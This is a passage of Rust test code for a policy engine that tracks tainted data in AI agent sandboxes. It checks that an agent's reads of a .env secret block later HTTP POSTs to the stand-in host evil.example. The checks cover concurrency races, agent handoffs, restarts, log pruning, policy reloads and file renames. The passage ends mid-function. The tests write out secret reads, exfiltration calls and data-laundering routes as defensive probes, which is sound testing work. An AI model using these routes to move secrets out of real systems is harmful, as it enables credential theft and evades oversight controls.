// ---------------------------------------------------------------------------
// Family 3: Persistence, Concurrency & Anti-Laundering (P1 - P11)
// ---------------------------------------------------------------------------

async fn case_p1(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = Arc::new(ctx.open_mem_pdp()?);
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let bound_a = NodeIdentity::new("agent-a", &g_a);

    // Step 0: decide(fs:read .env) -> Allow, deliberately delaying ::error record past concurrent exfil!
    let (read_allowed, read_decision, read_matched, read_status, read_err_code) = ctx
        .eval_pdp_step(
            &svc,
            "agent-a",
            "group-g",
            fs_read_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p1-read",
                "~/proj/.env",
                "read_content",
            ),
            None,
        );
    let tainted_after_read = ctx.tainted_count(&svc);

    // Step 1: Fire 4 concurrent exfil requests via Barrier BEFORE fs:read outcome is recorded!
    let race_probe_path = ctx.http_probe_path("step1");
    let race_hits_before = ctx.probe_upstream.hits_for_path(&race_probe_path);
    let barrier = Arc::new(Barrier::new(4));
    let mut handles = Vec::with_capacity(4);
    for i in 0..4usize {
        let s = Arc::clone(&svc);
        let b = Arc::clone(&barrier);
        let g = g_a.clone();
        handles.push(tokio::spawn(async move {
            b.wait().await;
            let bound = NodeIdentity::new("agent-a", &g);
            s.decide_with_envelope(
                http_ev(
                    "agent-a",
                    &g,
                    KIND_REQUEST,
                    &format!("p1-race-{i}"),
                    "evil.example",
                    443,
                    "POST",
                    "/race",
                ),
                None,
                Some(&bound),
            )
        }));
    }
    let mut any_allow = false;
    let mut race_rules = Vec::new();
    let mut race_rec_ok = false;
    let mut race_status = 200u16;
    let mut race_err_code: Option<String> = None;
    let mut race_unexpected_err = false;
    for (i, h) in handles.into_iter().enumerate() {
        match h.await? {
            Ok(resp) => {
                if resp.decision == DecisionKind::Allow {
                    any_allow = true;
                    race_status = 200;
                    race_err_code = None;
                    race_rules = resp
                        .determining_policies
                        .into_iter()
                        .map(|r| r.id)
                        .collect();
                    race_rec_ok = svc
                        .record_with_envelope(
                            http_ev(
                                "agent-a",
                                &g_a,
                                KIND_RESPONSE,
                                &format!("p1-race-{i}"),
                                "evil.example",
                                443,
                                "POST",
                                "/race",
                            ),
                            None,
                            Some(&bound_a),
                        )
                        .is_ok_and(|r| r.recorded);
                } else if !any_allow && race_rules.is_empty() {
                    race_rules = resp
                        .determining_policies
                        .into_iter()
                        .map(|r| r.id)
                        .collect();
                }
            }
            Err(api_err) => {
                let (st, code, dec) = decision_for_api_error(&api_err);
                if !any_allow {
                    if dec == "error" {
                        race_unexpected_err = true;
                        race_status = st;
                        race_err_code = Some(code);
                    } else if !race_unexpected_err && race_err_code.is_none() {
                        race_status = st;
                        race_err_code = Some(code);
                    }
                }
            }
        }
    }
    let race_decision = if any_allow {
        "allow"
    } else if race_unexpected_err {
        "error"
    } else {
        "deny"
    };
    if any_allow {
        ctx.probe_upstream.send_request(&race_probe_path).await?;
    }
    let race_side_effect = ctx.probe_upstream.hits_for_path(&race_probe_path) > race_hits_before;
    let tainted_after_race = ctx.tainted_count(&svc);

    // Delayed record of fs:read::error (must NOT roll back pre-propagated taint in B3).
    // Execution was cancelled with KIND_ERROR so no host file read side effect occurred.
    let read_recorded = if read_allowed {
        svc.record_with_envelope(
            fs_read_ev(
                "agent-a",
                &g_a,
                KIND_ERROR,
                "p1-read",
                "~/proj/.env",
                "read_content",
            ),
            None,
            Some(&bound_a),
        )
        .is_ok_and(|r| r.recorded)
    } else {
        false
    };

    let row0 = ctx.make_row(
        0,
        false,
        ACTION_FS_READ,
        "agent-a",
        "group-g",
        false,
        "allow",
        read_decision,
        &["fs_read"],
        read_matched,
        read_status,
        read_err_code,
        false,
        read_recorded,
        tainted_after_read,
        1,
        "fs:read .env with delayed error record (cancelled, no external read)",
        None,
        true,
        "control_plane",
    );
    let row1 = ctx.make_row(
        1,
        true,
        ACTION_HTTP_REQUEST,
        "agent-a",
        "group-g",
        false,
        "deny",
        race_decision,
        &["ifc_sink_flow_control", "ifc_flow_control"],
        race_rules,
        race_status,
        race_err_code,
        race_side_effect,
        race_rec_ok,
        tainted_after_race,
        1,
        "concurrent TOCTOU exfil before fs:read outcome record",
        None,
        true,
        "pdp_guarded_executor",
    );
    // Step 2: follow-up exfil after fs:read::error verifies no rollback of pre-propagated taint
    let row2 = ctx
        .decide_http_probe_step(
            &svc,
            2,
            true,
            ACTION_HTTP_REQUEST,
            "agent-a",
            "group-g",
            false,
            http_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p1-post-err",
                "evil.example",
                443,
                "POST",
                "/after-err",
            ),
            Some(http_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "p1-post-err",
                "evil.example",
                443,
                "POST",
                "/after-err",
            )),
            None,
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            1,
            "post-error exfil confirms no taint rollback",
        )
        .await?;
    Ok(vec![row0, row1, row2])
}

async fn case_p2(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = Arc::new(ctx.open_mem_pdp()?);
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");
    let bound_a = NodeIdentity::new("agent-a", &g_a);

    // Step 0: agent-a reads .env and records response immediately (so A is tainted even in B2c)
    let row0 = ctx.decide_exec_step(
        &svc,
        0,
        false,
        ACTION_FS_READ,
        "agent-a",
        "group-g",
        false,
        fs_read_ev(
            "agent-a",
            &g_a,
            KIND_REQUEST,
            "p2-read",
            "~/proj/.env",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-a",
            &g_a,
            KIND_RESPONSE,
            "p2-read",
            "~/proj/.env",
            "read_content",
        )),
        None,
        "allow",
        &["fs_read"],
        2,
        "agent-a reads .env and records response",
    )?;

    // Step 1: decide(agent:handoff A->B) -> Allow, delaying handoff::response past concurrent B exfil!
    let (ho_allowed, ho_decision, ho_matched, ho_status, ho_err_code) = ctx.eval_pdp_step(
        &svc,
        "agent-a",
        "group-g",
        handoff_ev(
            "agent-a",
            &g_a,
            "agent-b",
            &g_b,
            "default",
            KIND_REQUEST,
            "p2-ho",
        ),
        None,
    );
    let tainted_after_ho = ctx.tainted_count(&svc);

    // Step 2: 4 concurrent cross-group B exfil requests before handoff::response arrives
    let race_probe_path = ctx.http_probe_path("step2");
    let race_hits_before = ctx.probe_upstream.hits_for_path(&race_probe_path);
    let barrier = Arc::new(Barrier::new(4));
    let mut handles = Vec::with_capacity(4);
    for i in 0..4usize {
        let s = Arc::clone(&svc);
        let b = Arc::clone(&barrier);
        let g = g_b.clone();
        handles.push(tokio::spawn(async move {
            b.wait().await;
            let bound = NodeIdentity::new("agent-b", &g);
            s.decide_with_envelope(
                http_ev(
                    "agent-b",
                    &g,
                    KIND_REQUEST,
                    &format!("p2-race-{i}"),
                    "evil.example",
                    443,
                    "POST",
                    "/race",
                ),
                None,
                Some(&bound),
            )
        }));
    }
    let mut any_allow = false;
    let mut race_rules = Vec::new();
    let mut race_rec_ok = false;
    let mut race_status = 200u16;
    let mut race_err_code: Option<String> = None;
    let mut race_unexpected_err = false;
    let bound_b = NodeIdentity::new("agent-b", &g_b);
    for (i, h) in handles.into_iter().enumerate() {
        match h.await? {
            Ok(resp) => {
                if resp.decision == DecisionKind::Allow {
                    any_allow = true;
                    race_status = 200;
                    race_err_code = None;
                    race_rules = resp
                        .determining_policies
                        .into_iter()
                        .map(|r| r.id)
                        .collect();
                    race_rec_ok = svc
                        .record_with_envelope(
                            http_ev(
                                "agent-b",
                                &g_b,
                                KIND_RESPONSE,
                                &format!("p2-race-{i}"),
                                "evil.example",
                                443,
                                "POST",
                                "/race",
                            ),
                            None,
                            Some(&bound_b),
                        )
                        .is_ok_and(|r| r.recorded);
                } else if !any_allow && race_rules.is_empty() {
                    race_rules = resp
                        .determining_policies
                        .into_iter()
                        .map(|r| r.id)
                        .collect();
                }
            }
            Err(api_err) => {
                let (st, code, dec) = decision_for_api_error(&api_err);
                if !any_allow {
                    if dec == "error" {
                        race_unexpected_err = true;
                        race_status = st;
                        race_err_code = Some(code);
                    } else if !race_unexpected_err && race_err_code.is_none() {
                        race_status = st;
                        race_err_code = Some(code);
                    }
                }
            }
        }
    }
    let race_decision = if any_allow {
        "allow"
    } else if race_unexpected_err {
        "error"
    } else {
        "deny"
    };
    if any_allow {
        ctx.probe_upstream.send_request(&race_probe_path).await?;
    }
    let race_side_effect = ctx.probe_upstream.hits_for_path(&race_probe_path) > race_hits_before;
    let tainted_after_race = ctx.tainted_count(&svc);

    let ho_recorded = if ho_allowed {
        svc.record_with_envelope(
            handoff_ev(
                "agent-a",
                &g_a,
                "agent-b",
                &g_b,
                "default",
                KIND_RESPONSE,
                "p2-ho",
            ),
            None,
            Some(&bound_a),
        )
        .is_ok_and(|r| r.recorded)
    } else {
        false
    };

    let row1 = ctx.make_row(
        1,
        false,
        ACTION_AGENT_HANDOFF,
        "agent-a",
        "group-g",
        false,
        "allow",
        ho_decision,
        &["agent_handoff"],
        ho_matched,
        ho_status,
        ho_err_code,
        false,
        ho_recorded,
        tainted_after_ho,
        2,
        "cross-group handoff with delayed response record",
        None,
        true,
        "control_plane",
    );
    let row2 = ctx.make_row(
        2,
        true,
        ACTION_HTTP_REQUEST,
        "agent-b",
        "group-h",
        false,
        "deny",
        race_decision,
        &["ifc_sink_flow_control", "ifc_flow_control"],
        race_rules,
        race_status,
        race_err_code,
        race_side_effect,
        race_rec_ok,
        tainted_after_race,
        2,
        "concurrent cross-group callee exfil before handoff::response",
        None,
        true,
        "pdp_guarded_executor",
    );
    Ok(vec![row0, row1, row2])
}

async fn case_p3(ctx: CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let dir = tempfile::tempdir()?;
    let db_path = dir.path().join("p3.redb");
    let ret = RetentionConfig {
        retention_ns: NANOS_PER_SEC,
        ..RetentionConfig::default()
    };
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");
    let mut rows = Vec::new();

    {
        let svc = ctx.open_pdp(Some(db_path.clone()), ctx.base_ifc.clone(), ret, true, None)?;
        rows.push(ctx.decide_exec_step(
            &svc,
            0,
            false,
            ACTION_FS_READ,
            "agent-a",
            "group-g",
            false,
            fs_read_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p3-0",
                "~/proj/.env",
                "read_content",
            ),
            Some(fs_read_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "p3-0",
                "~/proj/.env",
                "read_content",
            )),
            None,
            "allow",
            &["fs_read"],
            2,
            "agent-a reads .env before restart",
        )?);
        rows.push(ctx.decide_exec_step(
            &svc,
            1,
            false,
            ACTION_FS_WRITE,
            "agent-a",
            "group-g",
            false,
            fs_write_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p3-1",
                "~/proj/persist_obj.txt",
            ),
            Some(fs_write_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "p3-1",
                "~/proj/persist_obj.txt",
            )),
            None,
            "allow",
            &["fs_write"],
            2,
            "agent-a writes persisted object before restart",
        )?);
    }

    tokio::time::sleep(Duration::from_millis(1_250)).await;

    let svc2 = ctx.open_pdp(Some(db_path), ctx.base_ifc.clone(), ret, true, None)?;
    rows.push(ctx.decide_exec_step(
        &svc2,
        2,
        false,
        ACTION_FS_READ,
        "agent-b",
        "group-h",
        false,
        fs_read_ev(
            "agent-b",
            &g_b,
            KIND_REQUEST,
            "p3-2",
            "~/proj/persist_obj.txt",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-b",
            &g_b,
            KIND_RESPONSE,
            "p3-2",
            "~/proj/persist_obj.txt",
            "read_content",
        )),
        None,
        "allow",
        &["fs_read"],
        2,
        "agent-b reads persisted object after PDP restart",
    )?);
    rows.push(
        ctx.decide_http_probe_step(
            &svc2,
            3,
            true,
            ACTION_HTTP_REQUEST,
            "agent-b",
            "group-h",
            false,
            http_ev(
                "agent-b",
                &g_b,
                KIND_REQUEST,
                "p3-3",
                "evil.example",
                443,
                "POST",
                "/after-restart",
            ),
            Some(http_ev(
                "agent-b",
                &g_b,
                KIND_RESPONSE,
                "p3-3",
                "evil.example",
                443,
                "POST",
                "/after-restart",
            )),
            None,
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            2,
            "exfil after PDP restart blocked by persisted object taint",
        )
        .await?,
    );
    Ok(rows)
}

async fn case_p4(ctx: CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let dir = tempfile::tempdir()?;
    let db_path = dir.path().join("p4.redb");
    let ret = RetentionConfig {
        retention_ns: NANOS_PER_SEC,
        ..RetentionConfig::default()
    };
    let svc = ctx.open_pdp(Some(db_path), ctx.base_ifc.clone(), ret, true, None)?;
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let mut rows = Vec::new();

    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        false,
        ACTION_FS_READ,
        "agent-a",
        "group-g",
        false,
        fs_read_ev(
            "agent-a",
            &g_a,
            KIND_REQUEST,
            "p4-0",
            "~/proj/.env",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-a",
            &g_a,
            KIND_RESPONSE,
            "p4-0",
            "~/proj/.env",
            "read_content",
        )),
        None,
        "allow",
        &["fs_read"],
        1,
        "agent-a reads .env under 1s retention",
    )?);

    tokio::time::sleep(Duration::from_millis(1_250)).await;
    let _ = svc.health();

    rows.push(
        ctx.decide_http_probe_step(
            &svc,
            1,
            true,
            ACTION_HTTP_REQUEST,
            "agent-a",
            "group-g",
            false,
            http_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p4-1",
                "evil.example",
                443,
                "POST",
                "/after-prune",
            ),
            Some(http_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "p4-1",
                "evil.example",
                443,
                "POST",
                "/after-prune",
            )),
            None,
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            1,
            "taint survives 1s log retention pruning",
        )
        .await?,
    );
    Ok(rows)
}

async fn case_p5(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let svc = ctx.open_mem_pdp()?;
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let mut rows = Vec::new();

    rows.push(ctx.decide_exec_step(
        &svc,
        0,
        false,
        ACTION_FS_READ,
        "agent-a",
        "group-g",
        false,
        fs_read_ev(
            "agent-a",
            &g_a,
            KIND_REQUEST,
            "p5-0",
            "~/proj/.env",
            "read_content",
        ),
        Some(fs_read_ev(
            "agent-a",
            &g_a,
            KIND_RESPONSE,
            "p5-0",
            "~/proj/.env",
            "read_content",
        )),
        None,
        "allow",
        &["fs_read"],
        1,
        "agent-a reads .env before hot policy reload",
    )?);

    let reloaded_src = format!("// hot-reload-p5\n{}", ctx.baseline.policy(false));
    let _ = svc.put_policies(reloaded_src)?;

    rows.push(
        ctx.decide_http_probe_step(
            &svc,
            1,
            true,
            ACTION_HTTP_REQUEST,
            "agent-a",
            "group-g",
            false,
            http_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p5-1",
                "evil.example",
                443,
                "POST",
                "/after-reload",
            ),
            Some(http_ev(
                "agent-a",
                &g_a,
                KIND_RESPONSE,
                "p5-1",
                "evil.example",
                443,
                "POST",
                "/after-reload",
            )),
            None,
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            1,
            "taint preserved across PUT /v1/policies hot reload",
        )
        .await?,
    );
    Ok(rows)
}

fn case_p6(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    const META_POLICY_SOURCE: &str = "dbox.policy.source";
    const META_POLICY_GENERATION: &str = "dbox.policy.generation";
    const META_LAST_TS_NS: &str = "dbox.last_ts_ns";
    const META_DELEGATION_STATE: &str = "dbox.deleg.state";
    const META_TAINT_CORE: &str = "dbox.taint.core";
    const META_TAINT_AUDIT: &str = "dbox.taint.audit";
    const META_TAINT_ALERTS: &str = "dbox.taint.alerts";
    const META_TAINT_SEQ: &str = "dbox.taint.seq";
    const META_ADMITTED_DELETES: &str = "dbox.admitted.deletes";
    const TAINT_BUCKET_COUNT: usize = 64;
    const DELEG_BUCKET_COUNT: usize = 64;

    let dir = tempfile::tempdir()?;
    let base_db = dir.path().join("p6_base.redb");
    let g_a = ctx.baseline.eff_group("agent-a", "group-g");

    {
        let svc = ctx.open_pdp(
            Some(base_db.clone()),
            ctx.base_ifc.clone(),
            RetentionConfig::default(),
            false,
            None,
        )?;
        let bound = NodeIdentity::new("agent-a", &g_a);
        // 1. Persist taint core state (record response so B2c persists too).
        if let Ok(r) = svc.decide_with_envelope(
            fs_read_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p6-env",
                "~/proj/.env",
                "read_content",
            ),
            None,
            Some(&bound),
        ) && r.decision == DecisionKind::Allow
        {
            let _ = svc.record_with_envelope(
                fs_read_ev(
                    "agent-a",
                    &g_a,
                    KIND_RESPONSE,
                    "p6-env",
                    "~/proj/.env",
                    "read_content",
                ),
                None,
                Some(&bound),
            );
        }
        // 2. Persist a non-empty sharded object bucket `dbox.taint.bucket.*`.
        if let Ok(r) = svc.decide_with_envelope(
            fs_write_ev(
                "agent-a",
                &g_a,
                KIND_REQUEST,
                "p6-obj",
                "~/proj/p6_bucket_obj.txt",
            ),
            None,
            Some(&bound),
        ) && r.decision == DecisionKind::Allow
        {
            let _ = svc.record_with_envelope(
                fs_write_ev(
                    "agent-a",
                    &g_a,
                    KIND_RESPONSE,
                    "p6-obj",
                    "~/proj/p6_bucket_obj.txt",
                ),
                None,
                Some(&bound),
            );
        }
        // 3. Persist delegation metadata.
        let _ = issue_root_if_sec(
            ctx,
            &svc,
            "user-p6",
            "task-p6-deleg",
            "agent-p6",
            "group-p6",
            &["fs:read:path=~/proj/**"],
            2,
            2,
            4,
            true,
            false,
            &[],
        )?;
        // 4. Persist admitted delete permit (leave unrecorded so permit stays on disk).
        let _ = svc.decide_with_envelope(
            fs_delete_ev("agent-a", &g_a, KIND_REQUEST, "p6-del", "~/proj/p6_tmp.txt"),
            None,
            Some(&bound),
        );
    }

    // Legacy baselines (B0/B1) disable SecurityConfig and do not persist security metadata:
    // never execute fake `patched == 0` tampering injection on them.
    if !ctx.baseline.has_security() {
        let open_res = ctx.open_pdp(
            Some(base_db),
            ctx.base_ifc.clone(),
            RetentionConfig::default(),
            false,
            None,
        );
        let (actual, err_code) = match open_res {
            Ok(_) => ("allow", None),
            Err(_) => ("error", Some("UNEXPECTED_STARTUP_ERROR".to_owned())),
        };
        return Ok(vec![ctx.make_row(
            0,
            true,
            "pdp:startup",
            "pdp",
            "system",
            false,
            "reject_startup",
            actual,
            &["CORRUPT_METADATA"],
            Vec::new(),
            0,
            err_code,
            false,
            false,
            None,
            1,
            "SecurityConfig disabled in legacy baseline: no persisted security metadata to corrupt",
            Some(false),
            false,
            "startup_recovery",
        )]);
    }

    // Inspect persisted metadata keys via DurableLog so we only inject corruption where target
    // metadata exists and strongly assert presence on persistence-enabled baselines.
    let (
        policy_src,
        policy_gen,
        last_ts,
        deleg_meta,
        deleg_buckets,
        taint_core_meta,
        taint_audit_meta,
        taint_alerts_meta,
        taint_seq_meta,
        admitted_meta,
        present_buckets,
        nonempty_bucket_indices,
    ) = {
        let log = DurableLog::open(&base_db)?;
        let policy_src = log.get_meta(META_POLICY_SOURCE)?;
        let policy_gen = log.get_meta(META_POLICY_GENERATION)?;
        let last_ts = log.get_meta(META_LAST_TS_NS)?;
        let deleg_meta = log.get_meta(META_DELEGATION_STATE)?;
        let mut deleg_buckets = Vec::new();
        for idx in 0..DELEG_BUCKET_COUNT {
            let key = format!("dbox.deleg.bucket.{idx:02}");
            if let Some(bytes) = log.get_meta(&key)? {
                deleg_buckets.push((key, bytes));
            }
        }
        let taint_core_meta = log.get_meta(META_TAINT_CORE)?;
        let taint_audit_meta = log.get_meta(META_TAINT_AUDIT)?;
        let taint_alerts_meta = log.get_meta(META_TAINT_ALERTS)?;
        let taint_seq_meta = log.get_meta(META_TAINT_SEQ)?;
        let admitted_meta = log.get_meta(META_ADMITTED_DELETES)?;
        let mut present_buckets = Vec::new();
        let mut nonempty_indices = Vec::new();
        for idx in 0..TAINT_BUCKET_COUNT {
            let key = format!("dbox.taint.bucket.{idx:02}");
            if let Some(bytes) = log.get_meta(&key)? {
                let is_nonempty = serde_json::from_slice::<JsonValue>(&bytes)
                    .ok()
                    .is_some_and(|v| {
                        let b = &v["bucket"];
                        b["objects"].as_array().is_some_and(|a| !a.is_empty())
                            || b["declassified_hashes"]
                                .as_array()
                                .is_some_and(|a| !a.is_empty())
                            || b["path_index"].as_object().is_some_and(|m| !m.is_empty())
                            || b["object_index"].as_object().is_some_and(|m| !m.is_empty())
                            || b["principals"].as_array().is_some_and(|a| !a.is_empty())
                            || b["principal_union_versions"]
                                .as_array()
                                .is_some_and(|a| !a.is_empty())
                    });
                if is_nonempty {
                    nonempty_indices.push(idx);
                }
                present_buckets.push((idx, key, bytes));
            }
        }
        (
            policy_src,
            policy_gen,
            last_ts,
            deleg_meta,
            deleg_buckets,
            taint_core_meta,
            taint_audit_meta,
            taint_alerts_meta,
            taint_seq_meta,
            admitted_meta,
            present_buckets,
            nonempty_indices,
        )
    };

    let require_all = matches!(
        ctx.baseline,
        Baseline::B2a | Baseline::B2b | Baseline::B2d | Baseline::B3
    );
    if require_all
        && (taint_core_meta.is_none()
            || nonempty_bucket_indices.is_empty()
            || deleg_meta.is_none()
            || admitted_meta.is_none())
    {
        return Err(format!(
            "P6/{}: missing expected persisted security metadata (taint_core={}, nonempty_buckets={}, deleg={}, admitted_deletes={})",
            ctx.baseline.as_str(),
            taint_core_meta.is_some(),
            nonempty_bucket_indices.len(),
            deleg_meta.is_some(),
            admitted_meta.is_some(),
        )
        .into());
    }

    let classify_startup =
        |res: Result<PdpService, PdpError>, require_missing_bucket: bool| match res {
            Err(PdpError::Storage(ref msg))
                if is_corrupt_metadata_error(msg)
                    && (!require_missing_bucket
                        || msg
                            .to_ascii_lowercase()
                            .contains("missing non-empty taint bucket")) =>
            {
                ("reject_startup", Some("CORRUPT_METADATA".to_owned()), false)
            }
            Err(_) => ("error", Some("UNEXPECTED_STARTUP_ERROR".to_owned()), false),
            Ok(_) => ("allow", None, true),
        };

    let mut rows = Vec::new();
    let mut step_idx = 0usize;

    let file_targets: [(&str, bool, &[u8], &str); 4] = [
        (
            "taint_core",
            taint_core_meta.is_some(),
            br#"{"v":1,"state":{"#,
            "corrupt persisted taint core metadata",
        ),
        (
            "taint_bucket",
            !nonempty_bucket_indices.is_empty(),
            br#"{"v":1,"bucket":{"#,
            "corrupt persisted sharded taint object bucket",
        ),
        (
            "deleg",
            deleg_meta.is_some(),
            br#"{"version":2,"bucket_count":64,"#,
            "corrupt persisted delegation metadata",
        ),
        (
            "admitted_deletes",
            admitted_meta.is_some(),
            br#"{"v":1,"permits":["#,
            "corrupt persisted admitted deletes metadata",
        ),
    ];

    for (tag, has_meta, needle, note) in file_targets {
        if !has_meta {
            continue;
        }
        let corrupt_db = dir.path().join(format!("p6_{tag}.redb"));
        fs::copy(&base_db, &corrupt_db)?;
        let patched = corrupt_marker_in_file(&corrupt_db, needle)?;
        if patched == 0 {
            return Err(format!(
                "P6/{}: failed to inject corruption for `{tag}` (patched=0)",
                ctx.baseline.as_str()
            )
            .into());
        }
        let open_res = ctx.open_pdp(
            Some(corrupt_db),
            ctx.base_ifc.clone(),
            RetentionConfig::default(),
            false,
            None,
        );
        let (actual, err_code, side_effect) = classify_startup(open_res, false);
        rows.push(ctx.make_row(
            step_idx,
            true,
            "pdp:startup",
            "pdp",
            "system",
            false,
            "reject_startup",
            actual,
            &["CORRUPT_METADATA"],
            Vec::new(),
            0,
            err_code,
            side_effect,
            false,
            Some(0),
            1,
            format!("{note} (patched={patched})"),
            Some(false),
            true,
            "startup_recovery",
        ));
        step_idx += 1;
    }

    // Missing non-empty sharded object bucket must reject startup fail-closed.
    if let (Some(core_bytes), Some(&dropped_idx)) =
        (taint_core_meta.as_ref(), nonempty_bucket_indices.first())
    {
        let missing_db = dir.path().join("p6_taint_bucket_missing.redb");
        {
            let dst = DurableLog::open(&missing_db)?;
            let mut writes: Vec<LogWrite<'_>> = Vec::new();
            if let Some(ref b) = policy_src {
                writes.push(LogWrite::Meta {
                    key: META_POLICY_SOURCE,
                    value: b,
                });
            }
            if let Some(ref b) = policy_gen {
                writes.push(LogWrite::Meta {
                    key: META_POLICY_GENERATION,
                    value: b,
                });
            }
            if let Some(ref b) = last_ts {
                writes.push(LogWrite::Meta {
                    key: META_LAST_TS_NS,
                    value: b,
                });
            }
            if let Some(ref b) = deleg_meta {
                writes.push(LogWrite::Meta {
                    key: META_DELEGATION_STATE,
                    value: b,
                });
            }
            for (key, bytes) in &deleg_buckets {
                writes.push(LogWrite::Meta { key, value: bytes });
            }
            if let Some(ref b) = admitted_meta {
                writes.push(LogWrite::Meta {
                    key: META_ADMITTED_DELETES,
                    value: b,
                });
            }
            writes.push(LogWrite::Meta {
                key: META_TAINT_CORE,
                value: core_bytes,
            });
            if let Some(ref b) = taint_audit_meta {
                writes.push(LogWrite::Meta {
                    key: META_TAINT_AUDIT,
                    value: b,
                });
            }
            if let Some(ref b) = taint_alerts_meta {
                writes.push(LogWrite::Meta {
                    key: META_TAINT_ALERTS,
                    value: b,
                });
            }
            if let Some(ref b) = taint_seq_meta {
                writes.push(LogWrite::Meta {
                    key: META_TAINT_SEQ,
                    value: b,
                });
            }
            for (idx, key, bytes) in &present_buckets {
                if *idx != dropped_idx {
                    writes.push(LogWrite::Meta { key, value: bytes });
                }
            }
            dst.commit(&writes)?;
        }
        let open_res = ctx.open_pdp(
            Some(missing_db),
            ctx.base_ifc.clone(),
            RetentionConfig::default(),
            false,
            None,
        );
        let (actual, err_code, side_effect) = classify_startup(open_res, true);
        rows.push(ctx.make_row(
            step_idx,
            true,
            "pdp:startup",
            "pdp",
            "system",
            false,
            "reject_startup",
            actual,
            &["CORRUPT_METADATA"],
            Vec::new(),
            0,
            err_code,
            side_effect,
            false,
            Some(0),
            1,
            format!("missing non-empty sharded taint bucket dbox.taint.bucket.{dropped_idx:02}"),
            Some(false),
            true,
            "startup_recovery",
        ));
    }
    Ok(rows)
}

async fn case_p7(ctx: &CaseCtx) -> AnyResult<Vec<EffectRow>> {
    let (_tmp_home, home) = make_temp_home()?;
    let env_path = write_proj_file(&home, ".env", "P7_SECRET=rename-anti-launder\n")?;
    let a_path = home.join("proj").join("a.txt");
    let b_path = home.join("proj").join("b.txt");
    let src_ov = home.join("proj").join("src_ov.txt");
    let existing = write_proj_file(&home, "existing.txt", "clean-existing\n")?;

    let upstream = UpstreamHttp::start().await?;
    let svc = ctx.open_mem_pdp()?;
    let srv = ObservedServer::start(svc, AuthConfig::default()).await?;

    let g_a = ctx.baseline.eff_group("agent-a", "group-g");
    let g_m = ctx.baseline.eff_group("agent-mover", "group-m");
    let g_b = ctx.baseline.eff_group("agent-b", "group-h");
    let g_b2 = ctx.baseline.eff_group("agent-b2", "group-h2");
    let g_b3 = ctx.baseline.eff_group("agent-b3", "group-h3");

    let node_a = DistributedBoxNode::new(make_node_config(
        &srv.url, "agent-a", &g_a, &home, None, None,
    ))?;
    let node_mover = DistributedBoxNode::new(make_node_config(
        &srv.url,
        "agent-mover",
        &g_m,
        &home,
        None,
        None,
    ))?;
    let node_b = DistributedBoxNode::new(make_node_config(
        &srv.url,
        "agent-b",
        &g_b,
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
        None,
    ))?;
    let node_b2 = DistributedBoxNode::new(make_node_config(
        &srv.url,
        "agent-b2",
        &g_b2,
        &home,
        Some(mitm_config_for_hosts(&["evil.example"])),
        None,
    ))?;

    // Agent A reads .env and writes a.txt and src_ov.txt in one shell invocation
    let _ = node_a
        .run_shell(&format!(
            "cat '{}' && echo 'secret-a' > '{}' && echo 'secret-ov' > '{}'",
            env_path.display(),
            a_path.display(),
            src_ov.display()
        ))
        .await?;

    // Part A: clean cross-group mover executes real `mv a.txt b.txt` -> B reads b.txt -> exfil blocked
    let _ = node_mover
        .run_shell(&format!("mv '{}' '{}'", a_path.display(), b_path.display()))
        .await?;
    let _ = node_b
        .run_shell(&format!("cat '{}'", b_path.display()))
        .await?;
    let evil_url = format!("http://evil.example:{}/upload", upstream.addr.port());
    let mut rows = Vec::new();
    rows.push(
        mitm_http_step(
            ctx,
            &srv,
            &upstream,
            &node_b,
            0,
            true,
            "agent-b",
            "group-h",
            false,
            "POST",
            &evil_url,
            "exfil-after-mv",
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            5,
            "real VFS mv a.txt b.txt preserves inode/move_id taint",
        )
        .await?,
    );

    // Part B: real overwrite rename `mv src_ov.txt existing.txt` -> B2 reads existing.txt -> exfil blocked
    let _ = node_mover
        .run_shell(&format!(
            "mv '{}' '{}'",
            src_ov.display(),
            existing.display()
        ))
        .await?;
    let _ = node_b2
        .run_shell(&format!("cat '{}'", existing.display()))
        .await?;
    rows.push(
        mitm_http_step(
            ctx,
            &srv,
            &upstream,
            &node_b2,
            1,
            true,
            "agent-b2",
            "group-h2",
            false,
            "POST",
            &evil_url,
            "exfil-after-overwrite-mv",
            "deny",
            &["ifc_sink_flow_control", "ifc_flow_control"],
            5,
            "real VFS overwrite rename joins taint into destination",
        )
        .await?,
    );

    // Part C: protocol fs:move without move_id falls back to parent directory supremum
    let bound_a = NodeIdentity::new("agent-a", &g_a);
    let _ = srv.service.decide_with_envelope(
        fs_write_ev(
            "agent-a",
            &g_a,
            KIND_REQUEST,
            "p7-nomid-w",
            "~/proj/nomid/src.txt",
        ),
        None,
